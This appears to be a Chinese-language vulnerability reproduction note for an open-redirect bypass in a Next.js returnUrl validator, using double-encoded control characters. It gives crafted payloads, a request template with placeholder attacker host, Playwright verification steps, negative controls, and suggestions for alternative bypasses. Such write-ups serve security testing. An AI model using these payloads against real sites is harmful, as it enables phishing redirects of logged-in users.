# Next.js returnUrl 控制字符绕过 → 开放重定向

## 前置条件
- 目标为 Next.js 前端，登录后某页面（本例 `/subscription`）消费 `?returnUrl=`，在有登录态时渲染「Go back to where you were?」弹窗（prompt 分支），弹窗内是 `<Link href={...}>Take me back</Link>`。
- 受害者已登录（登录态存 localStorage，本例为 PocketBase token `localStorage['pocketbase_auth']`，含 `token` + `record`）。
- 受害者点击 "Take me back"（纯点击触发，非自动跳转）。
- 验证需有头浏览器（Playwright + xvfb 即可），能写 localStorage 并拦后端接口。

## 代码依据（反解 chunk）
```
eN = H(query.returnUrl);
e7 = isAuthenticated && eN && handled !== eN && !userLoading
       ? (isNewSignup ? 'consume' : 'prompt') : 'none';
// 弹窗内 Link(href: y) = "Take me back"
```
校验器 H 逻辑：`decodeURIComponent(v)` → 正则 `^\/(?!\/)` → 排除 `./`、`..` → 通过则返回 v，否则 null。
漏点：正则只看**首字符**，不检查中间的 CR/LF/TAB；而 Next `resolveHref` 与 WHATWG `new URL()` 会剥离这些控制字符。

## 复现
第 1 步，构造双重编码的 returnUrl：
```
GET /subscription?returnUrl=%2F%250A%2F<attacker_host>%3A<port>%2F<path> HTTP/2
Host: <target>
User-Agent: <Chromium UA>
Cookie: <任意有效登录 cookie（若登录态只存 localStorage 则用注入脚本预置）>
```
解码次序：框架解一层 → `/%0A/<host>:<port>/<path>` → 校验器 H 再 decodeURIComponent → `/\n/<host>:<port>/<path>`。首字符是 `/`，第二个字符是换行 ⇒ 通过。

等价变体：`%0D`（`\r`）、`%09`（`\t`）、`%0A%09` 都成立。

第 2 步，确认 Link 已被污染：
```js
document.querySelector('a[href*="<host>"]').getAttribute('href')   // → "http://<host>:<port>/<path>"
new URL(href, location.href).origin                                  // → http://<host>:<port>
```
第 3 步，真实点击并确认顶层离开：
```js
await page.click('text=Take me back');
page.url()   // → http://<host>:<port>/<path>
```
攻击侧自建 HTTP 监听应记录 `GET <host>:<port> /<path>`，返回任意 body 证明落地。

## 阴性对照（用来排除「任何特殊字符都能跳」的误判）
- `returnUrl=%2F%255C%2F<host>%3A<port>%2F<path>`（反斜杠）→ href=`/<host>:<port>/<path>`，`new URL()` 解析为同源 `https://<target>/<host>:<port>/<path>`，点击不出站 ⇒ Next 已把 `\` 归一化。
- `returnUrl=%2F%2F<host>%2F<path>` 与 `%2F%252F%252F<host>...` → 不渲染弹窗、无 Take me back（校验器对 `//`、`///` 返回 null）。
两者都阴性，才能证明阳性来自控制字符而非校验器整体失效。

## 判据
1. 弹窗出现（说明走了 prompt 分支 ⇒ returnUrl 通过校验器）。
2. Link 的 href 在 DOM 里已是外部绝对 URL，`new URL(href, location.href).origin` 为外部域。
3. 真实点击后 `page.url()` 离开原站，且攻击侧监听收到请求。

## 失败常见原因
- **未登录**：`isAuthenticated=false` ⇒ 分支为 `'none'`，页面不弹窗，看着像没漏洞。先用拦截 auth-refresh / user-config / subscription-status 接口 + 自造未过期 JWT 造出登录态。
- **只编码一层**：直接传 `%0A` 会被框架先解掉，到校验器时已是裸换行，后续再被 strip，链接仍是同源路径。必须 `%250A`。
- **只看 curl 200**：SSR 返回的 HTML 不含弹窗，判定必须走浏览器 DOM。
- 新版 Next 在校验前就对 returnUrl 做 strip/parse ⇒ 控制字符失效，改测其他归一化差异（反斜杠、userinfo `@`、`%2f`、尾点、Tab 在不同 API 间的解析差异）。
- localStorage 里的 token 过期 ⇒ 接口 401，进入未登录分支。